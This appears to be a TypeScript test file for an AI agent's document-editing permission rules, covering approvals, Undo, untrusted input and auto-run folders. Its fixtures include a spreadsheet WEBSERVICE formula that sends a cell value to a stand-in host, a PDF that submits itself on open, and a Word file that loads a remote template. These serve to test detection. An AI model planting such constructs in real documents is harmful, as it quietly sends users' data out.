import assert from 'node:assert/strict';
import { mkdirSync } from 'node:fs';
import { type TestContext, test } from 'node:test';
import type { JsonObject } from '@xinu/proto';
import { PRESENT } from '../../src/access/rows.ts';
import type { Called } from '../../src/tools/types.ts';
import { PDFDocument, PDFName, PDFString } from '@cantoo/pdf-lib';
import { waysLeft } from '../../src/documents/pdf/by-itself.ts';
import { oneSheet } from '../fixtures/workbooks/book.ts';
import { makeWord, para, run } from '../fixtures/workbooks/docs.ts';
import { words } from '../support/core-tools.ts';
import type { AtWork } from '../support/engine-start.ts';
import { manifests, turnOn, wireAccess } from '../support/full-access.ts';
import { ruleIds } from '../support/policy-table.ts';
import { type Edits, PRICES, editTools, isDearer, made } from './support/edits.ts';
import { madeForm } from './support/made.ts';
import { signedForm, signer } from './support/signed.ts';

/** The tools for documents with the list of this build, which the owner has signed or not (R-535). */
async function withAccess(t: TestContext, isOn = true): Promise<Edits> {
  const x = await editTools(t, { wire: (h) => wireAccess(h, manifests(PRESENT)) });
  if (isOn) turnOn(x.p, [], PRESENT);
  return x;
}
const rules = (x: Edits, c: Called): string[] => ruleIds(x.actionOf(c).decision);
const create = (x: Edits, w: AtWork, name: string): Promise<Called> =>
  x.call(w, 'sheet', {
    ...{ op: 'create', path: x.path(name), kind: 'xlsx' },
    sheets: [{ name: 'Data', columns: [{ name: 'Item', type: 'text' }], rows: [['Tea']] }],
  });
async function alone(x: Edits, act: (w: AtWork) => Promise<Called>): Promise<Called> {
  const w = await x.p.atWork({ mode: 'ask' });
  const c = await act(w);
  await w.end();
  return c;
}
const isAsked = (x: Edits, c: Called, rule: string): void => {
  assert.equal(c.wait?.needs, 'approval', words(c));
  assert.ok(rules(x, c).includes(rule), rules(x, c).join());
};

/** Such a folder holds orders for agents, so no document in it is a plain one. */
const NOT_PLAIN = 'rules/prices.xlsx';

test('access.documents: a kept change of a document needs no yes with full access, and one without it', async (t) => {
  for (const isOn of [true, false])
    await t.test(isOn ? 'on' : 'off', async (t) => {
      const x = await withAccess(t, isOn);
      x.put(`papers/${NOT_PLAIN}`, PRICES);
      const c = await alone(x, (w) => x.edit(w, x.path(NOT_PLAIN)));
      if (!isOn) {
        isAsked(x, c, 'mode.ask');
        return;
      }
      made(c);
      assert.deepEqual(rules(x, c), ['full_access.own']);
      assert.ok(await isDearer(x.bytes(NOT_PLAIN)));
      await x.undo();
      assert.deepEqual(x.bytes(NOT_PLAIN), PRICES);
    });
});

test('access.documents: with full access rows go without a question, each is named afterwards, and Undo brings them back', async (t) => {
  const x = await withAccess(t);
  const rows = Array.from({ length: 120 }, (_, i): [string, string, number] => [
    `A-${i}`,
    i % 2 === 0 ? 'cancelled' : 'open',
    i + 0.5,
  ]);
  const old = oneSheet([['Order', 'State', 'Amount'], ...rows]);
  x.put('papers/orders.xlsx', old);
  const table = { sheet: 'Data', range: 'A1:C121', headerRows: 1 };
  const remove = [{ field: 'State', op: 'eq', value: 'cancelled' }];
  const c = await alone(x, (w) =>
    x.edit(w, x.path('orders.xlsx'), { changes: [{ op: 'arrange', table, remove }] }),
  );
  const answer = made(c);
  assert.deepEqual(rules(x, c), ['full_access.own']);
  assert.deepEqual(answer['counts'], { removed: 60, moved: 0, derived: 0 });
  assert.deepEqual(
    (answer['diff'] as { before: string; after: string }[]).map((d) => `${d.before}: ${d.after}`),
    rows.filter(([, state]) => state === 'cancelled').map((r) => `${r.join(' | ')}: taken out`),
  );
  assert.notDeepEqual(x.bytes('orders.xlsx'), old);
  await x.undo();
  assert.deepEqual(x.bytes('orders.xlsx'), old);
});

test('access.documents: a new document that Undo could not take back asks with full access', async (t) => {
  const x = await withAccess(t);
  const { kept } = x.p.port('fileParts');
  t.mock.method(kept, 'hasRoomFor', () => false);
  const c = await alone(x, (w) => create(x, w, 'tea.xlsx'));
  assert.equal(c.wait?.needs, 'approval', words(c));
  assert.deepEqual(rules(x, c), ['full_access.asks.not_kept']);
  assert.deepEqual(x.names(), []);
});

test('access.documents: after text from outside only a plain document goes on', async (t) => {
  const x = await withAccess(t);
  mkdirSync(x.path('rules'));
  const after = (name: string): Promise<Called> =>
    alone(x, (w) => {
      x.taint(w);
      return create(x, w, name);
    });
  made(await after('tea.xlsx'));
  const c = await after('rules/tea.xlsx');
  isAsked(x, c, 'tight.untrusted');
});

test('access.documents: one in a place that starts things asks each time, with full access and without', async (t) => {
  for (const isOn of [true, false])
    await t.test(isOn ? 'on' : 'off', async (t) => {
      const x = await withAccess(t, isOn);
      x.put('papers/.vscode/prices.xlsx', PRICES);
      const changed = await alone(x, (w) => x.edit(w, x.path('.vscode/prices.xlsx')));
      isAsked(x, changed, 'full_access.asks.starts');
      isAsked(x, await alone(x, (w) => create(x, w, '.vscode/tea.xlsx')), 'full_access.asks.starts');
      assert.deepEqual(x.bytes('.vscode/prices.xlsx'), PRICES);
    });
});

test('access.documents: a formula that hands the value to a service asks each time, in every mode', async (t) => {
  const rows = [['Price'], [4], [{ v: 1, f: '_xlfn.WEBSERVICE("https://a.example/?q="&A2)' }]];
  const changes = [{ op: 'set', sheet: 'Data', cells: [{ ref: 'A2', value: { n: '5' } }] }];
  // A permission as wide as they come: also after text from outside, and where it could tell something.
  const covers = { coversTainted: true, coversDisclosure: true };
  for (const by of ['full access', 'permission', 'run_everything'])
    await t.test(by, async (t) => {
      const x = await withAccess(t, by === 'full access');
      x.put('papers/sums.xlsx', oneSheet(rows));
      x.put(`papers/${NOT_PLAIN}`, PRICES);
      const subject = { kind: 'folder' as const, folderId: x.folderId };
      if (by !== 'full access') x.p.grant({ ...{ tool: 'sheet', operation: 'edit', subject }, ...covers });
      const mode = by === 'run_everything' ? by : 'ask';
      const change = async (name: string, more?: JsonObject): Promise<Called> => {
        const w = await x.p.atWork({ mode });
        const c = await x.edit(w, x.path(name), more);
        await w.end();
        return c;
      };
      made(await change(NOT_PLAIN));
      const c = await change('sums.xlsx', { changes });
      isAsked(x, c, 'full_access.asks.sends');
      const { rule, choices } = x.p.card(x.actionOf(c).id).body;
      assert.match(rule, /hands values to a service/);
      assert.deepEqual(choices, ['once', 'never', 'deny']);
      assert.equal(x.edits().length, 1);
    });
});

test('access.documents: a document in the workspace of its own run waits for no answer about a device', async (t) => {
  const x = await editTools(t);
  const strange = x.p.device('A Mac');
  x.p.tx((tx) =>
    tx.prepare("UPDATE devices SET let_in_by = 'dev_other' WHERE id = ?").run([strange.deviceId]),
  );
  const w = await x.p.atWork({ device: strange.deviceId });
  const [name, markdown] = ['tea', 'Tea costs 4.'];
  made(await x.call(w, 'files_write', { op: 'write', path: `${name}.md`, content: markdown }));
  made(
    await x.call(w, 'sheet', {
      ...{ op: 'create', path: `${name}.xlsx`, kind: 'xlsx' },
      sheets: [{ name: 'Data', columns: [{ name: 'Item', type: 'text' }], rows: [['Tea']] }],
    }),
  );
  made(await x.call(w, 'doc', { op: 'create', path: `${name}.docx`, kind: 'docx', markdown }));
  isAsked(x, await create(x, w, 'tea.xlsx'), 'device_cap');
});

test('access.documents: what a bot made out of text from outside stays that, and the owner’s own does not become it', async (t) => {
  const x = await withAccess(t);
  x.put('papers/own.xlsx', PRICES);
  made(
    await alone(x, (w) => {
      x.taint(w);
      return create(x, w, 'theirs.xlsx');
    }),
  );
  const isOwn = async (name: string): Promise<boolean> => {
    const w = await x.p.atWork({ mode: 'ask' });
    await x.read(w, x.path(name));
    const { labels } = x.labels.read(w.run.threadId);
    await w.end();
    return labels.ownFiles === true;
  };
  assert.deepEqual([await isOwn('own.xlsx'), await isOwn('theirs.xlsx')], [true, false]);
  made(await alone(x, (w) => x.edit(w, x.path('own.xlsx'))));
  assert.equal(await isOwn('own.xlsx'), true, 'an edit of it changes nothing in that');
});

test('access.documents: a form that would send itself when it is opened is filled without that', async (t) => {
  const x = await withAccess(t);
  const sends = (pdf: PDFDocument): void => {
    const F = { FS: 'URL', F: PDFString.of('https://example.org/in') };
    pdf.catalog.set(PDFName.of('OpenAction'), pdf.context.obj({ S: 'SubmitForm', F }));
  };
  x.put('papers/form.pdf', await madeForm(sends));
  x.put('papers/certified.pdf', await signedForm(signer(t), { as: 'certified', more: sends }));
  const fill = (name: string): Promise<Called> =>
    alone(x, async (w) => {
      await x.call(w, 'doc', { op: 'read', source: { path: x.path(name) } });
      const to = x.path(name.replace('.', ' filled.'));
      return x.call(w, 'doc', { op: 'pdf', source: { path: x.path(name) }, to, fields: { name: 'Robin' } });
    });
  const c = await fill('form.pdf');
  assert.match(JSON.stringify(made(c)['notes']), /sending the form: https:\/\/example\.org\/in/);
  // Nobody was asked: what is left is a new file like any other.
  assert.deepEqual(rules(x, c), ['free.file']);
  assert.deepEqual(await waysLeft(x.bytes('form filled.pdf')), []);
  // Nothing may go from under the signature of its publisher, so the owner is asked.
  const asked = await fill('certified.pdf');
  assert.equal(asked.wait?.needs, 'approval', words(asked));
  assert.match(
    JSON.stringify(x.p.card(x.actionOf(asked).id).body),
    /leads outside by itself.*sending the form/,
  );
  assert.deepEqual(x.names(), ['certified.pdf', 'form filled.pdf', 'form.pdf']);
});

test('access.documents: a letter that takes in something from another computer asks, and one with its own template does not', async (t) => {
  const x = await withAccess(t);
  const TYPE = 'http://schemas.openxmlformats.org/officeDocument/2006/relationships/attachedTemplate';
  const letter = (template: string): Buffer =>
    makeWord({
      ...{ body: para(run('The rent is 900 euros.')), settings: '<w:attachedTemplate r:id="t"/>' },
      parts: [
        [
          'word/_rels/settings.xml.rels',
          `<Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships"><Relationship Id="t" Type="${TYPE}" Target="${template}" TargetMode="External"/></Relationships>`,
        ],
      ],
    });
  const edit = (name: string, template: string): Promise<Called> =>
    alone(x, async (w) => {
      x.put(`papers/${name}`, letter(template));
      const baseTag = await x.read(w, x.path(name), 'doc');
      const edits = [{ find: '900', replace: '950' }];
      return x.call(w, 'doc', { op: 'edit', source: { path: x.path(name) }, baseTag, edits });
    });
  made(await edit('own.docx', 'file:///C:\\Templates\\letter.dotx'));
  const c = await edit('theirs.docx', 'https://example.org/letter.dotx');
  assert.equal(c.wait?.needs, 'approval', words(c));
  assert.match(
    JSON.stringify(x.p.card(x.actionOf(c).id).body),
    /leads outside by itself.*a template from https:\/\/example\.org/,
  );
});
